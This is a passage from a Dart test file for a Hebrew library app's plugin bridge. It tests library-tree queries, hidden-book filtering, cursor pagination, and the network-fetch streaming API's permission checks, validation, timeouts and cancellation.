          tabsBloc: _StubTabsBloc(),
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: _StubCalendarCubit(
            _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
          ),
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: _MockSearchRepository(),
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: _MockBookOpenCoordinator(),
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async => true,
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
        ),
        pluginRepository: _StubPluginRegistryRepository(),
      );
    });

    test('מחזיר את העץ המלא עם קטגוריות מקוננות וספרים', () async {
      final result = await adapter.execute(
        'library',
        'getTree',
        const {},
      ) as Map<String, dynamic>;

      expect(result['title'], 'ספריית אוצריא');
      expect(result['path'], '/');
      final topCategories = result['categories'] as List<dynamic>;
      expect(topCategories, hasLength(1));

      final tanach = topCategories.first as Map<String, dynamic>;
      expect(tanach['title'], 'תנך');
      expect(tanach['path'], '/תנך');

      final tanachBooks = tanach['books'] as List<dynamic>;
      expect(tanachBooks, hasLength(1));
      final genesis = tanachBooks.first as Map<String, dynamic>;
      expect(genesis['bookId'], 'בראשית');
      expect(genesis['type'], 'text');
      expect(genesis['author'], 'משה רבנו');
      expect(genesis['topics'], 'תורה');

      final subCategories = tanach['categories'] as List<dynamic>;
      expect(subCategories, hasLength(1));
      final rishonim = subCategories.first as Map<String, dynamic>;
      expect(rishonim['title'], 'ראשונים');
      final rashi =
          (rishonim['books'] as List<dynamic>).first as Map<String, dynamic>;
      expect(rashi['type'], 'pdf');
    });

    test('path מצמצם את העץ לתת-קטגוריה', () async {
      final result = await adapter.execute('library', 'getTree', const {
        'path': '/תנך/ראשונים',
      }) as Map<String, dynamic>;

      expect(result['title'], 'ראשונים');
      final books = result['books'] as List<dynamic>;
      expect((books.first as Map<String, dynamic>)['title'], 'רשי');
    });

    test('path שאינו קיים מחזיר null', () async {
      final result = await adapter.execute('library', 'getTree', const {
        'path': '/לא-קיים',
      });

      expect(result, isNull);
    });

    test('includeBooks=false משמיט את רשימות הספרים', () async {
      final result = await adapter.execute('library', 'getTree', const {
        'includeBooks': false,
      }) as Map<String, dynamic>;

      expect(result.containsKey('books'), isFalse);
      final tanach =
          (result['categories'] as List<dynamic>).first as Map<String, dynamic>;
      expect(tanach.containsKey('books'), isFalse);
      expect(tanach['title'], 'תנך');
    });

    Future<Map<String, dynamic>> page(Map<String, dynamic> args) async =>
        await adapter.execute('library', 'getBooksPage', args)
            as Map<String, dynamic>;

    PdfBook personal(int id) => PdfBook(
      id: id,
      title: 'רשי',
      path: '/tmp/$id.pdf',
      source: BookSource.user,
    );

    group('ספרים שהמשתמש הסתיר', () {
      const store = HiddenLibraryStore();
      tearDown(() => store.save(const HiddenLibrarySelection()));

      Future<List<Object?>> found(
        String action,
        Map<String, dynamic> args,
      ) async {
        final result = await adapter.execute('library', action, args);
        List<Object?> titles(Map node) => [
          for (final book in node['books'] as List? ?? const [])
            (book as Map)['title'],
          for (final child in node['categories'] as List? ?? const [])
            ...titles(child as Map),
        ];
        return result is List
            ? [for (final book in result) (book as Map)['title']]
            : titles(result as Map);
      }

      Future<void> expectBooks(List<String> expected) async {
        expect(await found('getTree', const {}), expected);
        expect(await found('getBooksPage', const {}), expected);
        expect(await found('findBooks', const {}), expected);
      }

      test('חיפוש כותרת מכבד הסתרת ספרי היברובוקס מקומיים', () async {
        final data = DataRepository.instance;
        final previous = data.localHebrewBooks;
        addTearDown(() => data.localHebrewBooks = previous);
        final hidden = PdfBook(
          title: 'חיבור בדיקה א',
          path: '/tmp/hidden-hb.pdf',
          topics: 'תורה',
          externalLibraryId: 'hb:51231',
        );
        final visible = PdfBook(
          title: 'חיבור בדיקה ב',
          path: '/tmp/visible-hb.pdf',
          externalLibraryId: 'hb:51232',
        );
        data.localHebrewBooks = Future.value([hidden, visible]);
        const query = {'query': 'חיבור בדיקה'};
        expect(
          await found('findBooks', query),
          unorderedEquals([hidden.title, visible.title]),
        );

        await store.save(
          HiddenLibrarySelection(bookKeys: {PerBookSettings.bookKey(hidden)}),
        );
        expect(await found('findBooks', query), [visible.title]);

        await store.save(
          const HiddenLibrarySelection(categoryPaths: {'/תנך'}),
        );
        expect(await found('findBooks', query), [visible.title]);
      });

      test('ספר מוסתר אינו נמסר ברשימות, וביטול ההסתרה מחזיר אותו', () async {
        final library = await DataRepository.instance.library;
        final hidden = library.subCategories.single.books.single;
        await expectBooks(['בראשית', 'רשי']);
        await store.save(
          HiddenLibrarySelection(bookKeys: {PerBookSettings.bookKey(hidden)}),
        );
        await expectBooks(['רשי']);
        await store.save(const HiddenLibrarySelection());
        await expectBooks(['בראשית', 'רשי']);
      });

      test('קטגוריה מוסתרת יורדת עם ספריה, גם בבקשה לפי נתיב', () async {
        await store.save(
          const HiddenLibrarySelection(categoryPaths: {'/תנך/ראשונים'}),
        );
        await expectBooks(['בראשית']);
        expect(
          await adapter.execute('library', 'getTree', const {
            'path': '/תנך/ראשונים',
          }),
          isNull,
        );
      });

      test('ספר שהספרייה הגדירה כלא מוצג אינו נמסר ברשימות', () async {
        final library = await DataRepository.instance.library;
        library.subCategories.single.books.add(
          TextBook(title: 'הגהות', listing: BookListing.unlisted),
        );
        await expectBooks(['בראשית', 'רשי']);
        final metadata = await adapter.execute(
          'library',
          'getBookMetadata',
          const {'bookId': 'הגהות'},
        );
        expect((metadata as Map)['title'], 'הגהות');
      });

      test('ספר מוסתר עדיין נמצא לפי זהות מפורשת', () async {
        final library = await DataRepository.instance.library;
        final hidden = library.subCategories.single.books.single;
        await store.save(
          HiddenLibrarySelection(bookKeys: {PerBookSettings.bookKey(hidden)}),
        );
        final metadata = await adapter.execute(
          'library',
          'getBookMetadata',
          const {'bookId': 'בראשית'},
        );
        expect((metadata as Map)['title'], 'בראשית');
      });

      test('סמן של getBooksPage תקף בין מנות, ופג כשההסתרה משתנה', () async {
        final library = await DataRepository.instance.library;
        final parent = library.subCategories.single;
        parent.books.addAll([personal(1), personal(2)]);
        await store.save(
          HiddenLibrarySelection(
            bookKeys: {PerBookSettings.bookKey(parent.books.first)},
          ),
        );
        final first = await page(const {'limit': 1});
        final next = {'limit': 1, 'cursor': first['nextCursor']};
        expect(((await page(next))['books'] as List), hasLength(1));
        await store.save(const HiddenLibrarySelection());
        await expectLater(page(next), throwsException);
      });
    });

    test('סינון לפי מקור בכל מדף, גם כששמות הספרים זהים', () async {
      final library = await DataRepository.instance.library;
      final parent = library.subCategories.single;
      parent.books.add(personal(1));
      parent.subCategories.single.books
        ..add(TextBook(title: 'רשי', source: BookSource.attached('other')))
        ..add(personal(2));

      const args = {'source': 'user', 'limit': 1};
      final first = await page(args);
      final book = (first['books'] as List).single as Map;
      expect(book['source'], 'user');
      expect(book['type'], 'pdf');
      expect(book['bookUid'], 'uid:1');
      expect(book['categoryPath'], '/תנך');
      expect(first['nextCursor'], isA<String>());

      final next = {...args, 'cursor': first['nextCursor']};
      final last = await page(next);
      expect(await page(next), last);
      final other = (last['books'] as List).single as Map;
      expect(other['bookUid'], 'uid:2');
      expect(other['categoryPath'], '/תנך/ראשונים');
      expect(last['nextCursor'], isNull);
    });

    test('19,296 ספרי PDF אישיים בתיקייה אחת, בלי דילוג או כפילות', () async {
      final library = await DataRepository.instance.library;
      library.subCategories.single.books
        ..clear()
        ..addAll(List.generate(19296, personal));
      String? cursor;
      var count = 0;
      var pages = 0;
      do {
        final result = await page({
          'source': 'user',
          'limit': 500,
          'cursor': cursor,
        });
        final books = result['books'] as List;
        expect(books.length, inInclusiveRange(1, 500));
        for (final book in books.cast<Map>()) {
          expect(book['id'], count++);
        }
        cursor = result['nextCursor'] as String?;
        expect(++pages, lessThanOrEqualTo(39));
      } while (cursor != null);
      expect(count, 19296);
      expect(pages, 39);
    });

    test('מגבלת הבתים שומרת את הספר הבא למנה הבאה', () async {
      final library = await DataRepository.instance.library;
      final author = List.filled(70000, 'א').join();
      library.books.addAll([
        personal(1)..author = author,
        personal(2)..author = author,
      ]);
      final first = await page({'source': 'user'});
      expect(utf8.encode(jsonEncode(first)).length, lessThan(256 * 1024));
      expect(((first['books'] as List).single as Map)['id'], 1);
      final last = await page({
        'source': 'user',
        'cursor': first['nextCursor'],
      });
      expect(((last['books'] as List).single as Map)['id'], 2);
      expect(last['nextCursor'], isNull);

      library.books.first.author = '$author$author';
      await expectLater(
        page({'source': 'user'}),
        throwsA(
          predicate((e) => e.toString().contains('error.payload_too_large')),
        ),
      );
    });

    test('מקור ריק, פרמטרים שגויים וסמן מקטלוג או ממקור אחר', () async {
      expect(await page({'source': 'user'}), {'books': [], 'nextCursor': null});
      final first = await page({'limit': 1});
      final book = (first['books'] as List).single as Map;
      expect(book['author'], 'משה רבנו');
      expect(book['topics'], 'תורה');
      final cursor = first['nextCursor'] as String;
      final invalid = throwsA(
        predicate((e) => e.toString().contains('error.invalid_params')),
      );
      for (final args in <Map<String, dynamic>>[
        for (final value in [0, -1, 501, 1.5, '2']) {'limit': value},
        {'source': 'personal'},
        {'cursor': 1},
        {'cursor': 'bad'},
        {'cursor': '${cursor}0'},
        {'cursor': cursor, 'source': 'user'},
      ]) {
        await expectLater(page(args), invalid);
      }
      final old = await DataRepository.instance.library;
      DataRepository.instance.library = Future.value(
        Library(categories: old.subCategories),
      );
      await expectLater(page({'cursor': cursor}), invalid);
    });

    test('החלפת הקטלוג בזמן הטעינה פוסלת את המנה הישנה', () async {
      final repository = DataRepository.instance;
      final oldLibrary = await repository.library;
      final oldLoad = Completer<Library>();
      repository.library = oldLoad.future;
      final pending = page({});

      repository.library = Future.value(Library(categories: []));
      oldLoad.complete(oldLibrary);

      await expectLater(
        pending,
        throwsA(
          predicate((e) => e.toString().contains('error.invalid_params')),
        ),
      );
      expect(await page({}), {'books': [], 'nextCursor': null});
    });

    test('ביטול הרשאה בזמן ההמתנה מונע מסירה של המנה', () async {
      final gate = Completer<void>();
      final registry = _StubPluginRegistryRepository()
        ..permissionGrant = true
        ..permissionGate = gate;
      final handler = PluginBridgeHandler(
        adapter.plugin,
        adapter: adapter,
        registry: registry,
      );
      final pending = handler.handleRpcForTesting([
        {
          'method': 'library.getBooksPage',
          'payload': {'source': 'user'},
        },
      ]);
      PluginRegistryRepository.revokePendingFileAccess(adapter.plugin.pluginId);
      gate.complete();
      final response = await pending as Map;
      expect(response['success'], isFalse);
      expect(response['error']['code'], 'error.permission_denied');
    });
  });

  group('PluginBridgeAdapter.network', () {
    late _StubPluginRegistryRepository pluginRegistryRepository;
    late PluginBridgeAdapter adapter;

    setUp(() {
      pluginRegistryRepository = _StubPluginRegistryRepository()
        ..permissionGrant = true;

      adapter = PluginBridgeAdapter(
        _buildInstalledPlugin(
          permissions: const ['network.access'],
          networkEnabled: true,
          networkAllowlist: const [],
        ),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
          tabsBloc: _StubTabsBloc(),
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: _StubCalendarCubit(
            _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
          ),
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: _MockSearchRepository(),
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: _MockBookOpenCoordinator(),
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async => true,
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
        ),
        pluginRepository: pluginRegistryRepository,
      );
    });

    test(
      'network.fetchStream חוסם גם URL מובנה אם המניפסט של התוסף לא הצהיר עליו',
      () async {
        await expectLater(
          () => adapter.execute(
            'network',
            'fetchStream',
            const {
              'url': 'https://nakdan.dicta.org.il/api',
              '__streamId': 'network_perm_1',
            },
            eventSink: (_, _) async {},
          ),
          throwsA(
            isA<Exception>().having(
              (e) => e.toString(),
              'message',
              contains('error.forbidden'),
            ),
          ),
        );
      },
    );

    test(
      'network.fetchStream ל-localhost נחסם כשיש רק network.access (לא localhost)',
      () async {
        pluginRegistryRepository.permissionGrants = const {
          'network.access': true,
          'network.localhost': false,
        };
        final loopbackAdapter = PluginBridgeAdapter(
          _buildInstalledPlugin(
            permissions: const ['network.localhost'],
            networkEnabled: true,
            networkAllowlist: const ['127.0.0.1'],
          ),
          dependencies: _buildNetworkDeps(),
          pluginRepository: pluginRegistryRepository,
        );

        await expectLater(
          () => loopbackAdapter.execute(
            'network',
            'fetchStream',
            const {
              'url': 'http://127.0.0.1:11434/api/tags',
              '__streamId': 'network_perm_2',
            },
            eventSink: (_, _) async {},
          ),
          throwsA(
            isA<Exception>().having(
              (e) => e.toString(),
              'message',
              contains('error.permission_denied'),
            ),
          ),
        );
      },
    );

    test(
      'network.fetchStream לאינטרנט נחסם כשיש רק network.localhost',
      () async {
        pluginRegistryRepository.permissionGrants = const {
          'network.access': false,
          'network.localhost': true,
        };
        final internetAdapter = PluginBridgeAdapter(
          _buildInstalledPlugin(
            permissions: const ['network.localhost'],
            networkEnabled: true,
            networkAllowlist: const ['https://nakdan.dicta.org.il/api'],
          ),
          dependencies: _buildNetworkDeps(),
          pluginRepository: pluginRegistryRepository,
        );

        await expectLater(
          () => internetAdapter.execute(
            'network',
            'fetchStream',
            const {
              'url': 'https://nakdan.dicta.org.il/api',
              '__streamId': 'network_perm_3',
            },
            eventSink: (_, _) async {},
          ),
          throwsA(
            isA<Exception>().having(
              (e) => e.toString(),
              'message',
              contains('error.permission_denied'),
            ),
          ),
        );
      },
    );

    test(
      'network.fetchStream חסום כשהמניפסט כיבה network.enabled גם אם יש grant ו-allowlist',
      () async {
        final disabledAdapter = PluginBridgeAdapter(
          _buildInstalledPlugin(
            permissions: const ['network.access'],
            networkEnabled: false,
            networkAllowlist: const ['https://nakdan.dicta.org.il/api'],
          ),
          dependencies: PluginBridgeDependencies(
            historyBloc: _MockHistoryBloc(),
            tabsBloc: _StubTabsBloc(),
            navigationBloc: _MockNavigationBloc(),
            calendarCubit: _StubCalendarCubit(
              _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
            ),
            workspaceBloc: _MockWorkspaceBloc(),
            searchRepository: _MockSearchRepository(),
            personalNotesRepository: _MockPersonalNotesRepository(),
            bookOpenCoordinator: _MockBookOpenCoordinator(),
            themePayloadBuilder: () => <String, dynamic>{},
            showConfirmDialog: ({required title, required content}) async =>
                true,
            showWarningDialog: ({
              required title,
              required content,
              required subtitle,
            }) async => true,
          ),
          pluginRepository: pluginRegistryRepository,
        );

        await expectLater(
          () => disabledAdapter.execute(
            'network',
            'fetchStream',
            const {
              'url': 'https://nakdan.dicta.org.il/api',
              '__streamId': 'network_perm_4',
            },
            eventSink: (_, _) async {},
          ),
          throwsA(
            isA<Exception>().having(
              (e) => e.toString(),
              'message',
              contains('error.permission_denied'),
            ),
          ),
        );
      },
    );
  });

  group('PluginBridgeAdapter.network.fetchStream (HTTP contract)', () {
    late _StubPluginRegistryRepository pluginRegistryRepository;

    PluginBridgeAdapter buildAdapter(PluginNetworkFetchService fetchService) {
      return PluginBridgeAdapter(
        _buildInstalledPlugin(
          permissions: const ['network.access'],
          networkEnabled: true,
          networkAllowlist: const ['https://nakdan.dicta.org.il/api'],
        ),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
          tabsBloc: _StubTabsBloc(),
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: _StubCalendarCubit(
            _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
          ),
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: _MockSearchRepository(),
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: _MockBookOpenCoordinator(),
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async => true,
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
        ),
        pluginRepository: pluginRegistryRepository,
        networkFetchService: fetchService,
      );
    }

    setUp(() {
      pluginRegistryRepository = _StubPluginRegistryRepository()
        ..permissionGrant = true;
    });

    test('POST מעביר method/headers/body ומזרים את הגוף', () async {
      late http.BaseRequest captured;
      final fetchService = PluginNetworkFetchService(
        client: MockClient((req) async {
          captured = req;
          return http.Response('{"data":[]}', 200);
        }),
      );
      final adapter = buildAdapter(fetchService);
      final chunks = <Map<String, dynamic>>[];

      await adapter.execute(
        'network',
        'fetchStream',
        const {
          'url': 'https://nakdan.dicta.org.il/api',
          'method': 'POST',
          'headers': {'Content-Type': 'application/json;charset=UTF-8'},
          'body': '{"task":"nakdan"}',
          '__streamId': 'network_contract_post',
        },
        eventSink: (_, event) async =>
            chunks.add(event['chunk'] as Map<String, dynamic>),
      );

      expect(captured.method, 'POST');
      expect(
        captured.headers['content-type'],
        'application/json;charset=UTF-8',
      );
      expect((captured as http.Request).body, '{"task":"nakdan"}');
      expect(chunks.first['type'], 'response');
      expect(chunks.first['status'], 200);
      expect(chunks.first['ok'], isTrue);
      expect(
        chunks.where((c) => c['type'] == 'data').map((c) => c['body']).join(),
        '{"data":[]}',
      );
      adapter.dispose();
    });

    test('סטטוס שאינו 2xx מוחזר עם ok=false', () async {
      final fetchService = PluginNetworkFetchService(
        client: MockClient((req) async => http.Response('err', 500)),
      );
      final adapter = buildAdapter(fetchService);
      final chunks = <Map<String, dynamic>>[];

      await adapter.execute(
        'network',
        'fetchStream',
        const {
          'url': 'https://nakdan.dicta.org.il/api',
          '__streamId': 'network_contract_500',
        },
        eventSink: (_, event) async =>
            chunks.add(event['chunk'] as Map<String, dynamic>),
      );

      expect(chunks.first['status'], 500);
      expect(chunks.first['ok'], isFalse);
      adapter.dispose();
    });

    test('method לא תקין נדחה לפני ביצוע הבקשה', () async {
      var hit = false;
      final fetchService = PluginNetworkFetchService(
        client: MockClient((req) async {
          hit = true;
          return http.Response('', 200);
        }),
      );
      final adapter = buildAdapter(fetchService);

      await expectLater(
        () => adapter.execute(
          'network',
          'fetchStream',
          const {
            'url': 'https://nakdan.dicta.org.il/api',
            'method': 'POST DELETE',
            '__streamId': 'network_contract_method',
          },
          eventSink: (_, _) async {},
        ),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('invalid method'),
          ),
        ),
      );
      expect(hit, isFalse);
    });

    test('body שאינו מחרוזת נדחה ב-invalid_params לפני ביצוע הבקשה', () async {
      var hit = false;
      final fetchService = PluginNetworkFetchService(
        client: MockClient((req) async {
          hit = true;
          return http.Response('', 200);
        }),
      );
      final adapter = buildAdapter(fetchService);

      await expectLater(
        () => adapter.execute(
          'network',
          'fetchStream',
          const {
            'url': 'https://nakdan.dicta.org.il/api',
            'method': 'POST',
            'body': {'task': 'nakdan'},
            '__streamId': 'network_contract_body_type',
          },
          eventSink: (_, _) async {},
        ),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('error.invalid_params: body'),
          ),
        ),
      );
      expect(hit, isFalse);
    });

    test('timeoutMs מעל התקרה נדחה לפני ביצוע הבקשה', () async {
      var hit = false;
      final fetchService = PluginNetworkFetchService(
        client: MockClient((req) async {
          hit = true;
          return http.Response('', 200);
        }),
      );
      final adapter = buildAdapter(fetchService);

      await expectLater(
        () => adapter.execute(
          'network',
          'fetchStream',
          const {
            'url': 'https://nakdan.dicta.org.il/api',
            'timeoutMs': 120001,
            '__streamId': 'network_contract_timeout',
          },
          eventSink: (_, _) async {},
        ),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('timeoutMs'),
          ),
        ),
      );
      expect(hit, isFalse);
    });

    test('fetchStream שולח metadata ואז מקטעי גוף בלי לצבור אותם', () async {
      final responseBody = StreamController<List<int>>();
      final fetchService = PluginNetworkFetchService(
        client: MockClient.streaming((request, bodyStream) async {
          return http.StreamedResponse(
            responseBody.stream,
            200,
            headers: {'content-type': 'application/x-ndjson'},
          );
        }),
      );
      final adapter = buildAdapter(fetchService);
      final events = <Map<String, dynamic>>[];
      var completed = false;

      final execution = adapter
          .execute(
            'network',
            'fetchStream',
            const {
              'url': 'https://nakdan.dicta.org.il/api',
              '__streamId': 'network_test_1',
            },
            eventSink: (topic, payload) async {
              expect(topic, '__otzaria.network.fetchStream.chunk');
              events.add(payload);
            },
          )
          .whenComplete(() => completed = true);
      while (events.isEmpty) {
        await Future<void>.delayed(Duration.zero);
      }

      final metadata = events.single['chunk'] as Map<String, dynamic>;
      expect(metadata['sequence'], 0);
      expect(metadata['type'], 'response');
      expect(metadata['status'], 200);
      expect(metadata['ok'], isTrue);
      expect(metadata['headers']['content-type'], 'application/x-ndjson');

      responseBody.add(utf8.encode('{"id":1}\n'));
      while (events.length < 2) {
        await Future<void>.delayed(Duration.zero);
      }
      expect(completed, isFalse);
      expect(events[1]['chunk'], {
        'sequence': 1,
        'type': 'data',
        'body': '{"id":1}\n',
      });

      await responseBody.close();
      final result = await execution as Map<String, dynamic>;
      expect(result, {'completed': true, 'cancelled': false, 'chunks': 2});
      adapter.dispose();
    });

    test('fetchStream מפצל מנת שרת גדולה בלי לחצות surrogate pair', () async {
      final prefix = 'a' * 32767;
      final payload = '$prefix😀${'b' * 10000}';
      final fetchService = PluginNetworkFetchService(
        client: MockClient.streaming((request, bodyStream) async {
          return http.StreamedResponse(Stream.value(utf8.encode(payload)), 200);
        }),
      );
      final adapter = buildAdapter(fetchService);
      final fragments = <String>[];

      await adapter.execute(
        'network',
        'fetchStream',
        const {
          'url': 'https://nakdan.dicta.org.il/api',
          '__streamId': 'network_large_chunk_1',
        },
        eventSink: (topic, event) async {
          final chunk = event['chunk'] as Map<String, dynamic>;
          if (chunk['type'] == 'data') fragments.add(chunk['body'] as String);
        },
      );

      expect(fragments, hasLength(2));
      expect(fragments.every((part) => part.length <= 32768), isTrue);
      expect(fragments.join(), payload);
      expect(fragments.first.endsWith('a'), isTrue);
      expect(fragments.last.startsWith('😀'), isTrue);
      adapter.dispose();
    });

    test('fetchStream ניתן לביטול גם בזמן ההמתנה לכותרות', () async {
      final requestStarted = Completer<void>();
      final fetchService = PluginNetworkFetchService(
        client: MockClient.streaming((request, bodyStream) async {
          final abortable = request as http.AbortableRequest;
          requestStarted.complete();
          await abortable.abortTrigger;
          throw http.RequestAbortedException(request.url);
        }),
      );
      final adapter = buildAdapter(fetchService);

      final execution = adapter.execute('network', 'fetchStream', const {
        'url': 'https://nakdan.dicta.org.il/api',
        '__streamId': 'network_cancel_1',
      }, eventSink: (topic, payload) async {});
      await requestStarted.future;
      final cancellation = await adapter.execute(
        'network',
        'fetchStream',
        const {
          '__cancelStreamId': 'network_cancel_1',
        },
      ) as Map<String, dynamic>;
      final result = await execution as Map<String, dynamic>;

      expect(cancellation['cancelled'], isTrue);
      expect(result['completed'], isFalse);
      expect(result['cancelled'], isTrue);
      adapter.dispose();
    });

    test('ביטול fetchStream בזמן בדיקת הרשאה אינו הולך לאיבוד', () async {
      final gate = Completer<void>();
      pluginRegistryRepository.permissionGate = gate;
      var hit = false;
      final fetchService = PluginNetworkFetchService(
        client: MockClient((request) async {
          hit = true;
          return http.Response('unexpected', 200);
        }),
      );
      final adapter = buildAdapter(fetchService);

      final execution = adapter.execute('network', 'fetchStream', const {
        'url': 'https://nakdan.dicta.org.il/api',
        '__streamId': 'network_pending_cancel_1',
      }, eventSink: (topic, payload) async {});
      await Future<void>.delayed(Duration.zero);
      final cancellation = await adapter.execute(
        'network',
        'fetchStream',
        const {
          '__cancelStreamId': 'network_pending_cancel_1',
        },
      ) as Map<String, dynamic>;
      gate.complete();
      final result = await execution as Map<String, dynamic>;

      expect(cancellation['cancelled'], isFalse);
      expect(result, {'completed': false, 'cancelled': true});
      expect(hit, isFalse);
      adapter.dispose();
    });

    test('fetchStream מחיל timeout על גוף תגובה שלא הסתיים', () async {
      final responseBody = StreamController<List<int>>();
      final fetchService = PluginNetworkFetchService(
        client: MockClient.streaming((request, bodyStream) async {
          return http.StreamedResponse(responseBody.stream, 200);
        }),
      );
      final adapter = buildAdapter(fetchService);

      await expectLater(
        adapter.execute('network', 'fetchStream', const {
          'url': 'https://nakdan.dicta.org.il/api',
          'timeoutMs': 5,
          '__streamId': 'network_timeout_1',
        }, eventSink: (topic, payload) async {}),
        throwsA(isA<TimeoutException>()),
      );
      await responseBody.close();
      adapter.dispose();
    });

    test('fetchStream אינו סופר ל-timeout מסירה איטית לדף מושהה', () async {
      final fetchService = PluginNetworkFetchService(
        client: MockClient((request) async => http.Response('catalog', 200)),
      );
      final adapter = buildAdapter(fetchService);
      final bodies = <String>[];

      final result = await adapter.execute(
        'network',
        'fetchStream',
        const {
          'url': 'https://nakdan.dicta.org.il/api',
          'timeoutMs': 50,
          '__streamId': 'network_slow_page_1',
        },
        eventSink: (topic, event) async {
          await Future<void>.delayed(const Duration(milliseconds: 250));
          final chunk = event['chunk'] as Map<String, dynamic>;
          if (chunk['type'] == 'data') bodies.add(chunk['body'] as String);
        },
      ) as Map<String, dynamic>;

      expect(result['completed'], isTrue);
      expect(bodies.join(), 'catalog');
      adapter.dispose();
    });

    // מסירה שאינה מסתיימת, מול שרת TCP אמיתי: החיבור חייב להשתחרר.
    for (final (name, contentLength, body) in [
      ('גוף שלא הסתיים נותק ב-timeout', 1000, 'partial'),
      ('גוף גדול מהחוצץ נותק ב-timeout', 64 << 20, 'x' * (64 << 20)),
    ]) {
      test('fetchStream עם מסירה תקועה: $name', () async {
        final server = await ServerSocket.bind(InternetAddress.loopbackIPv4, 0);
        final disconnected = Completer<void>();
        void closed([Object? _, StackTrace? _]) {
          if (!disconnected.isCompleted) disconnected.complete();
        }

        server.listen((socket) {
          unawaited(socket.done.then<void>((_) {}, onError: closed));
          var answered = false;
          socket.listen(
            (_) {
              if (answered) return;
              answered = true;
              socket.write(
                'HTTP/1.1 200 OK\r\ncontent-length: $contentLength\r\n\r\n',
              );
              socket.write(body);
            },
            onError: closed,
            onDone: closed,
          );
        });
        final client = _LoopbackClient(server.port);
        final adapter = buildAdapter(PluginNetworkFetchService(client: client));
        final delivery = Completer<void>();
        addTearDown(() async {
          if (!delivery.isCompleted) delivery.complete();
          adapter.dispose();
          client.close();
          await server.close();
        });

        final execution = adapter.execute(
          'network',
          'fetchStream',
          const {
            'url': 'https://nakdan.dicta.org.il/api',
            'timeoutMs': 300,
            '__streamId': 'network_stuck_1',
          },
          eventSink: (_, _) => delivery.future,
        );
        final failure = expectLater(
          execution,
          throwsA(isA<TimeoutException>()),
        );

        await disconnected.future.timeout(const Duration(seconds: 5));
        delivery.complete();
        await failure;
      });
    }

    test('fetchStream ממשיך לקרוא אחרי שהחוצץ התמלא והדף חזר', () async {
      final part = 'x' * (1 << 20);
      final adapter = buildAdapter(
        PluginNetworkFetchService(
          client: MockClient.streaming(
            (request, _) async => http.StreamedResponse(
              Stream.fromIterable([
                for (var i = 0; i < 10; i++) utf8.encode(part),
              ]),
              200,
            ),
          ),
        ),
      );
      var received = 0;
      var first = true;
      final result = await adapter.execute(
        'network',
        'fetchStream',
        const {
          'url': 'https://nakdan.dicta.org.il/api',
          '__streamId': 'network_large_1',
        },
        eventSink: (_, event) async {
          if (first) {
            first = false;
            await Future<void>.delayed(const Duration(milliseconds: 100));
          }
          final chunk = event['chunk'] as Map<String, dynamic>;
          if (chunk['type'] == 'data') {
            received += (chunk['body'] as String).length;
          }
        },
      ) as Map<String, dynamic>;

      expect(result['completed'], isTrue);
      expect(received, 10 << 20);
      adapter.dispose();
    });

    test('fetchStream מפסיק לקרוא ב-UTF-8 פגום גם בזמן מסירה', () async {
      final stoppedReading = Completer<void>();
      final responseBody = StreamController<List<int>>(
        onCancel: stoppedReading.complete,
      );
      final deliveryStarted = Completer<void>();
      final delivery = Completer<void>();
      final adapter = buildAdapter(
        PluginNetworkFetchService(
          client: MockClient.streaming(
            (_, _) async => http.StreamedResponse(responseBody.stream, 200),
          ),
        ),
      );
      addTearDown(() {
        adapter.dispose();
        unawaited(responseBody.close());
      });

      final execution = adapter.execute(
        'network',
        'fetchStream',
        const {
          'url': 'https://nakdan.dicta.org.il/api',
          '__streamId': 'network_bad_utf8',
        },
        eventSink: (_, _) {
          if (!deliveryStarted.isCompleted) deliveryStarted.complete();
          return delivery.future;
        },
      );
      final failure = expectLater(execution, throwsFormatException);
      await deliveryStarted.future;
      responseBody.add(utf8.encode('valid'));
      responseBody.add([0xFF]);

      try {
        await stoppedReading.future.timeout(const Duration(seconds: 1));
      } finally {
        delivery.complete();
        await failure;
      }
    });

    test('fetchStream מגביל לארבעה זרמים אחרי בדיקות הרשאה מקבילות', () async {
      final permission = Completer<void>();
      pluginRegistryRepository.permissionGate = permission;
      final response = Completer<http.Response>();
      var requests = 0;
      final adapter = buildAdapter(
        PluginNetworkFetchService(
          client: MockClient((_) {
            requests++;
            return response.future;
          }),
        ),
      );
      addTearDown(adapter.dispose);

      final executions = [
        for (var i = 0; i < 5; i++)
          adapter.execute('network', 'fetchStream', {
            'url': 'https://nakdan.dicta.org.il/api',
            '__streamId': 'network_concurrent_$i',
          }, eventSink: (_, _) async {}),
      ];
      final rejection = expectLater(
        executions.last,
        throwsA(predicate((error) => '$error'.contains('error.rate_limited'))),
      );
      permission.complete();
      await Future<void>.delayed(Duration.zero);
      response.complete(http.Response('catalog', 200));

      await Future.wait(executions.take(4));
      await rejection;
      expect(requests, 4);
    });

    test('fetchStream דורש תעבורת stream פנימית', () async {
      final fetchService = PluginNetworkFetchService(
        client: MockClient((request) async => http.Response('ok', 200)),
      );
      final adapter = buildAdapter(fetchService);

      await expectLater(
        adapter.execute('network', 'fetchStream', const {
          'url': 'https://nakdan.dicta.org.il/api',
          '__streamId': 'network_no_transport_1',
        }),
        throwsA(
